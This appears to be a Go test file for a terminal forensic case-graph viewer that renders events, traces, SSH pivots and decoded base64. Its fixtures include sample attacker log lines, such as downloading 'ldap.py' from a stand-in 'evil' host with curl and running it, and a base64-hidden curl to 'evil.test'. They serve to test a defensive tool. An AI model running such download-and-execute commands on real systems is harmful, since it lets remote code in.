package main

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestClipAndPadRunes(t *testing.T) {
	if got := clipRunes("hello\nworld", 20); got != "hello world" {
		t.Fatalf("unexpected clip: %q", got)
	}
	if got := clipRunes("abcdefghijklmno", 8); got != "abcde..." {
		t.Fatalf("unexpected ellipsis clip: %q", got)
	}
	if got := padRunes("hi", 5); len([]rune(got)) != 5 {
		t.Fatalf("expected padded width 5, got %d (%q)", len([]rune(got)), got)
	}
}

func TestVisibleRuneLenAndRenderBoxAlignment(t *testing.T) {
	styled := ansiAccent + "hello" + ansiReset + " " + ansiRed + "world" + ansiReset
	if got := visibleRuneLen(styled); got != 11 {
		t.Fatalf("expected visible length 11, got %d", got)
	}
	box := renderBox("Events (2)", "FINDINGS", []string{styled, "short"}, 40, 5, true, ansiAccent)
	if len(box) != 5 {
		t.Fatalf("expected box height 5, got %d", len(box))
	}
	for i, ln := range box {
		if got := visibleRuneLen(ln); got != 40 {
			t.Fatalf("line %d width mismatch: got %d, want 40 (%q)", i, got, ln)
		}
	}
	spark := renderSparkline([]int{0, 2, 5, 10, 3, 1}, 12)
	if got := visibleRuneLen(spark); got != 12 {
		t.Fatalf("expected sparkline width 12, got %d", got)
	}
}

func TestRenderEventsAndLeadupView(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary: GraphSummary{
			DBPath:     "case.db",
			Events:     12,
			Findings:   3,
			Nodes:      4,
			Edges:      5,
			Traces:     1,
			HostsCount: 2,
			SevCounts:  map[string]int{"critical": 1, "high": 1, "medium": 1},
			Sparkline:  []int{1, 2, 5, 3, 8, 2},
			TimeStart:  "2026-12-01 10:00:00",
			TimeEnd:    "2026-12-01 10:15:00",
		},
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", Text: "curl http://evil/ldap.py -o ldap.py", Severity: "high", RuleName: "curl"},
			{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Source: "auth.log", Text: "python3 ldap.py", Severity: "critical", RuleName: "exec"},
		},
		SelectedEventIdx: 1,
		PinnedEvents:     map[int]bool{2: true},
		Leadup: &EventLeadup{
			Target:      EventListItem{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			LinkedNodes: []Node{{ID: 1, NodeType: "artifact", Label: "ldap.py"}},
			Steps: []LeadupStep{
				{StepIndex: 1, EventID: 1, Stage: "trace", Reason: "TRACE:ORIGIN-001", TS: "2026-12-01 10:00:00", Host: "web01", Text: "curl http://evil/ldap.py -o ldap.py"},
				{StepIndex: 2, EventID: 2, Stage: "target", Reason: "TARGET EVENT", IsTarget: true, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			},
		},
		LeadupSelIdx: 1,
	}

	out := RenderScreen(app, 110, 32)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "[1] Events & Trace", "Activity Timeline", "PIN:1", "TRACE:ORIGIN-001", "TARGET", "python3 ldap.py", "↓"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected events view to contain %q", needle)
		}
	}

	app.openExtractModal()
	outExt := RenderScreen(app, 110, 32)
	if !strings.Contains(outExt, "Extract Copyable Report / CSV") || !strings.Contains(outExt, "pinned") {
		t.Fatalf("expected smart extract modal pre-filled for pinned events")
	}
}

func TestRenderThreePaneLayoutAndModal(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Summary: GraphSummary{
			DBPath: "case.db",
			Nodes:  2,
			Edges:  1,
			Events: 1,
			Traces: 1,
		},
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high", InDegree: 0, OutDegree: 1, EventCount: 1, TraceCount: 1},
			{ID: 2, NodeKey: "ip:10.10.10.50", NodeType: "ip", Label: "10.10.10.50", Severity: "high", InDegree: 1, OutDegree: 0, EventCount: 1, TraceCount: 1},
		},
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			OutboundEdges: []Edge{
				{ID: 10, SrcNodeID: 1, DstNodeID: 2, RelType: "SSH_TO", SrcType: "host", SrcLabel: "web01", DstType: "ip", DstLabel: "10.10.10.50", TS: "2026-12-01 10:00:00", TraceCode: "SEQ-001"},
			},
			Events: []EventItem{
				{ID: 5, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", LineNo: 12, Text: "ssh svc@10.10.10.50", Role: "command_exec"},
			},
			Traces: []TraceItem{
				{ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Cred -> SSH", Severity: "critical", Steps: []TraceStep{{StepIndex: 1, Stage: "pivot", Summary: "SSH pivot"}}},
			},
		},
		FocusPane:    PaneGraph,
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	out := RenderScreen(app, 100, 30)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "web01", "SSH_TO", "10.10.10.50", "SEQ-001", "ssh svc@10.10.10.50"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected rendered frame to contain %q", needle)
		}
	}

	app.InspectorTab = TabTraces
	outTr := RenderScreen(app, 100, 30)
	if !strings.Contains(outTr, "Cred -> SSH") {
		t.Fatalf("expected Traces tab to contain trace title")
	}

	app.Modal = &ModalState{Kind: ModalHelp, Title: "Keybindings Help"}
	outHelp := RenderScreen(app, 100, 30)
	if !strings.Contains(outHelp, "Keybindings Help") {
		t.Fatalf("expected Help modal overlay")
	}
}

func TestRPCResponseDecode(t *testing.T) {
	raw := `{"id":1,"ok":true,"result":{"nodes":[{"id":1,"node_key":"host:web01","node_type":"host","label":"web01","severity":"high"}]}}`
	var resp rpcResponse
	if err := json.Unmarshal([]byte(raw), &resp); err != nil {
		t.Fatalf("unmarshal failed: %v", err)
	}
	if !resp.OK {
		t.Fatalf("expected ok=true")
	}
	var payload struct {
		Nodes []Node `json:"nodes"`
	}
	if err := json.Unmarshal(resp.Result, &payload); err != nil {
		t.Fatalf("result unmarshal failed: %v", err)
	}
	if len(payload.Nodes) != 1 || payload.Nodes[0].Label != "web01" {
		t.Fatalf("unexpected decoded nodes: %+v", payload.Nodes)
	}
}

func TestParseKeysMultiAndSS3(t *testing.T) {
	burst := []byte("\x1b[B\x1b[Bjj\x1bOA\x1b[1;5D\x1b[5~\x1b[Z\x1b[200~")
	evs, consumed := parseKeys(burst)
	if consumed != len(burst) {
		t.Fatalf("expected all %d bytes consumed, got %d", len(burst), consumed)
	}
	want := []KeyEvent{
		{Kind: KeyDown},
		{Kind: KeyDown},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyUp},
		{Kind: KeyLeft},
		{Kind: KeyPgUp},
		{Kind: KeyShiftTab},
	}
	if len(evs) != len(want) {
		t.Fatalf("expected %d events, got %d: %+v", len(want), len(evs), evs)
	}
	for i := range want {
		if evs[i] != want[i] {
			t.Fatalf("event %d mismatch: got %+v, want %+v", i, evs[i], want[i])
		}
	}

	partial := []byte{'a', 0xc3}
	evs2, c2 := parseKeys(partial)
	if c2 != 1 || len(evs2) != 1 || evs2[0].Rune != 'a' {
		t.Fatalf("unexpected partial UTF-8 parse: consumed=%d evs=%+v", c2, evs2)
	}
}

func TestInspectorCacheAndCappedHeader(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
		},
		Detail: &NodeDetail{
			Node:          Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			InboundEdges:  []Edge{{ID: 1, SrcType: "ip", SrcLabel: "10.0.0.1", RelType: "SSH_TO", DstType: "host", DstLabel: "web01"}},
			OutboundEdges: []Edge{{ID: 2, SrcType: "host", SrcLabel: "web01", RelType: "SSH_TO", DstType: "ip", DstLabel: "10.0.0.2"}},
			TotalInbound:  12,
			TotalOutbound: 45,
			Events:        []EventItem{{ID: 1, TS: "2026-12-01 10:00:00", Role: "cmd", Source: "auth", LineNo: 1, Text: "ssh 10.0.0.2"}},
		},
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	lines1 := app.buildInspectorLines(80)
	lines2 := app.buildInspectorLines(80)
	if len(lines1) == 0 || &lines1[0] != &lines2[0] {
		t.Fatalf("expected cached inspector lines slice to be reused")
	}

	out := RenderScreen(app, 100, 24)
	if !strings.Contains(out, "in:1/12") || !strings.Contains(out, "out:1/45") {
		t.Fatalf("expected capped edge counts in header, got: %s", out)
	}

	app.Nodes = append(app.Nodes, Node{ID: 2, NodeKey: "host:db01", NodeType: "host", Label: "db01"})
	app.SelectedNodeIdx = 1
	app.LoadingNodeID = 2
	outLoad := RenderScreen(app, 100, 24)
	if !strings.Contains(outLoad, "Loading node detail db01...") {
		t.Fatalf("expected loading indicator in header")
	}
}

func TestTracesDecodedBase64ToggleAndExtractDefault(t *testing.T) {
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewGraph,
		FocusPane:    PaneInspector,
		InspectorTab: TabTraces,
		ShowDecoded:  true,
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "critical"},
			Traces: []TraceItem{
				{
					ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Encoded Exec", Severity: "critical",
					Steps: []TraceStep{
						{
							StepIndex: 1, Stage: "exec", Summary: "Base64 command",
							EventTS:      "2026-12-01 10:00:00",
							EventText:    "echo Y3VybCBodHRwOi8vZXZpbC50ZXN0 | base64 -d",
							EventDecoded: "curl http://evil.test",
						},
					},
				},
			},
		},
	}
	onOut := RenderScreen(app, 110, 30)
	if !strings.Contains(onOut, "[B64]") || !strings.Contains(onOut, "curl http://evil.test") || !strings.Contains(onOut, "B:b64 ON") {
		t.Fatalf("expected decoded base64 text in Traces tab when ShowDecoded=true, got: %s", onOut)
	}

	app.ShowDecoded = false
	offOut := RenderScreen(app, 110, 30)
	if strings.Contains(offOut, "curl http://evil.test") || !strings.Contains(offOut, "press B to show") || !strings.Contains(offOut, "B:b64 OFF") {
		t.Fatalf("expected hidden base64 prompt in Traces tab when ShowDecoded=false, got: %s", offOut)
	}

	app.ShowDecoded = true
	app.openExtractModal()
	if app.Modal == nil || app.Modal.Fields[0].Value != "node_traces" || app.Modal.Fields[4].Value != "y" {
		t.Fatalf("expected extract modal to default to node_traces + Decode B64=y, got: %+v", app.Modal)
	}

	// Verify Lead-Up Trace also displays decoded Base64 sub-line
	app.Modal = nil
	app.ActiveView = ViewEvents
	app.Leadup = &EventLeadup{
		Target: EventListItem{ID: 7, TS: "2026-12-01 10:00:00", Host: "web01"},
		Steps: []LeadupStep{
			{StepIndex: 1, EventID: 7, Stage: "target", IsTarget: true, TS: "2026-12-01 10:00:00", Host: "web01", Text: "echo ...", DecodedText: "curl http://evil.test/ldap.py"},
		},
	}
	luOut := RenderScreen(app, 110, 28)
	if !strings.Contains(luOut, "curl http://evil.test/ldap.py") || !strings.Contains(luOut, "[B64]") {
		t.Fatalf("expected Lead-Up Trace to render decoded Base64 line")
	}
}
